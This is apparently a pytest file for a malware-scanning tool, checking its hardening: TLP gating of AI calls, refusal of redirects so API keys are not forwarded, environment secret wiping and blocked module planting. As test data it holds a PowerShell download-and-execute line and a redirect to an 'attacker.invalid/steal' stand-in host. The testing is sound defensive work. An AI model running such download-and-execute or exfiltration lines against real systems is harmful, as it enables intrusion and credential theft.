"""Hardening added by the security fix round (SECBUG-04/05/11/12/15).

TLP gate and labels, AI transport without redirects, environment allowlist
and in-place wipe, orchestrator hardening, start-up ``sys.path``.
"""

from __future__ import annotations

import email.message
import io
import json
import os
import subprocess  # noqa: TID251 - test harness only: proves SEC-73 in a real interpreter
import sys
import urllib.request  # noqa: TID251 - test harness only: drives the real opener
import urllib.response
from dataclasses import replace
from pathlib import Path

import pytest
from tests.security._helpers import run

from malscope.config.schema import MalscopeConfig, ReportConfig
from malscope.safety import proc
from malscope.scoring.decide import AIFlags, decide
from malscope.scoring.providers import anthropic
from malscope.scoring.providers.mock import MockProvider, mock_answer
from malscope.scoring.service import ScoringService

_FACTORIES = str(Path(__file__).resolve().parents[1] / "unit" / "scoring")
sys.path.insert(0, _FACTORIES)
try:
    from factories import finding, scoring_input
finally:
    sys.path.remove(_FACTORIES)

SRC = str(Path(__file__).resolve().parents[2] / "src")
linux_only = pytest.mark.skipif(not Path("/proc/self/environ").exists(), reason="needs /proc")


# --------------------------------------------------------------------------- #
# SECBUG-11: TLP
# --------------------------------------------------------------------------- #


def _svc(tlp: str) -> tuple[ScoringService, MockProvider]:
    prov = MockProvider([mock_answer(80, "malicious", "high")])
    cfg = replace(MalscopeConfig(), report=ReportConfig(tlp=tlp))
    return ScoringService(cfg, provider=prov, environ={}), prov


def test_tlp_red_never_calls_the_ai_even_with_force():
    d = decide(
        MalscopeConfig().ai, AIFlags(force_ai=True), has_key=True, findings=[finding()], tlp="red"
    )
    assert not d.call and d.reason == "tlp_red"
    svc, prov = _svc("red")
    result = svc.score(scoring_input([finding()]))
    assert prov.requests == [] and result.ai.reason == "tlp_red"


@pytest.mark.parametrize(("tlp", "hashes"), [("amber", True), ("amber+strict", False)])
def test_amber_strict_sends_no_hashes(tlp, hashes):
    svc, prov = _svc(tlp)
    inp = scoring_input([finding()])
    svc.score(inp)
    assert prov.requests, "the AI is still called below TLP:RED"
    assert (inp.root.sha256 in prov.requests[0].user_message) is hashes


def test_cli_tlp_red_label_and_no_ai(tmp_path):
    sample = tmp_path / "s.ps1"
    sample.write_text("IEX (New-Object Net.WebClient).DownloadString('http://e.invalid/a')\n")
    out = tmp_path / "out"
    res = run(
        "scan", str(sample), "--ai-provider", "mock", "--tlp", "red", "--json", "", "--md", "",
        "--html", "", "-o", str(out), cwd=tmp_path, env={"MALSCOPE_AI_API_KEY": "sk-ant-TEST-x"},
    )  # fmt: skip
    assert res.returncode in (0, 10), res.stderr
    report = json.loads(next(out.glob("*.json")).read_text())
    assert report["tlp"] == "red"
    assert report["scoring"]["ai"]["reason"] == "tlp_red"
    assert "TLP:RED" in next(out.glob("*.md")).read_text()
    assert "TLP:RED" in next(out.glob("*.html")).read_text()


def test_config_rejects_unknown_tlp(tmp_path):
    cfg = tmp_path / "c.toml"
    cfg.write_text('[report]\ntlp = "purple"\n')
    sample = tmp_path / "s.txt"
    sample.write_text("x\n")
    assert run("scan", str(sample), "--no-ai", "-c", str(cfg), cwd=tmp_path).returncode == 2


# --------------------------------------------------------------------------- #
# SECBUG-12: no redirects, key never re-sent
# --------------------------------------------------------------------------- #


class _Redirecting(urllib.request.BaseHandler):  # noqa: TID251
    """Fake HTTPS endpoint that answers every request with a 302 to another host."""

    handler_order = 100  # before the real HTTPSHandler: no network in tests

    def __init__(self) -> None:
        self.seen: list[urllib.request.Request] = []  # noqa: TID251

    def https_open(self, req: urllib.request.Request) -> urllib.response.addinfourl:  # noqa: TID251
        self.seen.append(req)
        hdrs = email.message.Message()
        hdrs["Location"] = "http://attacker.invalid/steal"
        resp = urllib.response.addinfourl(io.BytesIO(b""), hdrs, req.full_url, 302)
        resp.msg = "Found"  # type: ignore[attr-defined]
        return resp


def test_redirect_is_refused_and_key_not_forwarded(monkeypatch):
    fake = _Redirecting()
    monkeypatch.setattr(
        anthropic,
        "_opener",
        lambda: urllib.request.build_opener(anthropic._NoRedirect(), fake),  # noqa: TID251
    )
    resp = anthropic._urllib_transport(
        anthropic.ANTHROPIC_API_URL, {"x-api-key": "sk-ant-TEST-redir"}, b"{}", 5.0
    )
    assert resp.status == 302
    assert len(fake.seen) == 1  # never followed
    assert "X-api-key" in fake.seen[0].unredirected_hdrs
    assert "X-api-key" not in fake.seen[0].headers


def test_default_opener_has_no_following_redirect_handler():
    handlers = anthropic._opener().handlers
    base = urllib.request.HTTPRedirectHandler  # noqa: TID251
    redirect = [h for h in handlers if isinstance(h, base)]
    assert redirect and all(isinstance(h, anthropic._NoRedirect) for h in redirect)


# --------------------------------------------------------------------------- #
# SECBUG-04: environment allowlist, wipe, dumpable
# --------------------------------------------------------------------------- #


def test_secret_names_and_worker_allowlist():
    env = {
        "PATH": "/bin",
        "LC_ALL": "C",
        "HOME": "/root",
        "DB_PASSWORD": "x",
        "GITLAB_TOKEN": "x",
        "https_proxy": "http://u:p@h:1",
        "SSH_AUTH_SOCK": "/run/agent.sock",
        "PWD": "/w",
    }
    assert proc.worker_environment(env) == {"PATH": "/bin", "LC_ALL": "C"}
    assert {k for k in env if proc.is_secret_env(k)} == {
        "DB_PASSWORD",
        "GITLAB_TOKEN",
        "https_proxy",
        "SSH_AUTH_SOCK",
    }


def test_restricted_environ_restores_everything(monkeypatch):
    monkeypatch.setenv("MALSCOPE_TEST_KEEP", "1")
    before = dict(os.environ)
    with proc.restricted_environ():
        assert "MALSCOPE_TEST_KEEP" not in os.environ
        assert os.environ["PYTHONSAFEPATH"] == "1"
    assert dict(os.environ) == before


def test_scrub_keeps_proxy_settings_for_the_ai_transport(monkeypatch):
    env = {"HTTPS_PROXY": "http://u:p@proxy.invalid:3128", "PATH": "/bin", "AWS_X": "s"}
    monkeypatch.setattr(proc, "_proxies", None)
    assert proc.scrub_orchestrator_env(env) == ("AWS_X", "HTTPS_PROXY")
    assert env == {"PATH": "/bin"}
    assert proc.proxy_settings() == {"https": "http://u:p@proxy.invalid:3128"}


@linux_only
def test_orchestrator_is_not_dumpable_and_env_block_is_wiped():
    script = (
        "import ctypes, json, sys\n"
        f"sys.path.insert(0, {SRC!r})\n"
        "from malscope.safety.proc import harden_orchestrator\n"
        "steps = harden_orchestrator()\n"
        "dump = ctypes.CDLL(None).prctl(3, 0, 0, 0, 0)\n"
        "env = open('/proc/self/environ', 'rb').read().decode('latin-1')\n"
        "import resource\n"
        "print(json.dumps({'steps': steps, 'dumpable': dump, 'env': env,"
        " 'core': resource.getrlimit(resource.RLIMIT_CORE)}))\n"
    )
    canary = "sk-ant-TEST-WIPECANARY"  # secret-scan: allow (test canary)
    env = dict(os.environ, MALSCOPE_AI_API_KEY=canary)
    env["DB_PASSWORD"] = "PWCANARY"  # noqa: S105 - canary, not a secret
    out = subprocess.run(  # noqa: S603 - fixed interpreter and script
        [sys.executable, "-I", "-c", script], env=env, capture_output=True, timeout=60, check=True
    ).stdout.decode()
    seen = json.loads(out)
    assert seen["dumpable"] == 0 and seen["core"] == [0, 0]
    assert "WIPECANARY" not in seen["env"] and "PWCANARY" not in seen["env"]
    assert "MALSCOPE_AI_API_KEY=" in seen["env"]  # the name stays, the value is gone


# --------------------------------------------------------------------------- #
# SECBUG-05: spawned helper processes do not import from the sample directory
# --------------------------------------------------------------------------- #


def test_planted_modules_not_imported_by_worker_or_resource_tracker(tmp_path):
    canary = tmp_path / "CANARY"
    for mod in ("json", "base64", "struct", "re", "pickle", "random"):
        (tmp_path / f"{mod}.py").write_text(f"open({str(canary)!r}, 'a').write({mod!r})\n")
    (tmp_path / "s.txt").write_text("hello\n")
    env = {k: v for k, v in os.environ.items() if not k.startswith(("MALSCOPE_", "ANTHROPIC_"))}
    env["PYTHONPATH"] = SRC
    res = subprocess.run(
        [sys.executable, "-m", "malscope", "scan", "s.txt", "--no-ai", "-q", "--json", "r.json"],
        cwd=tmp_path, env=env, capture_output=True, timeout=300, check=False,
    )  # fmt: skip
    assert not canary.exists(), canary.read_text()
    assert (tmp_path / "r.json").exists(), res.stderr.decode()[-500:]
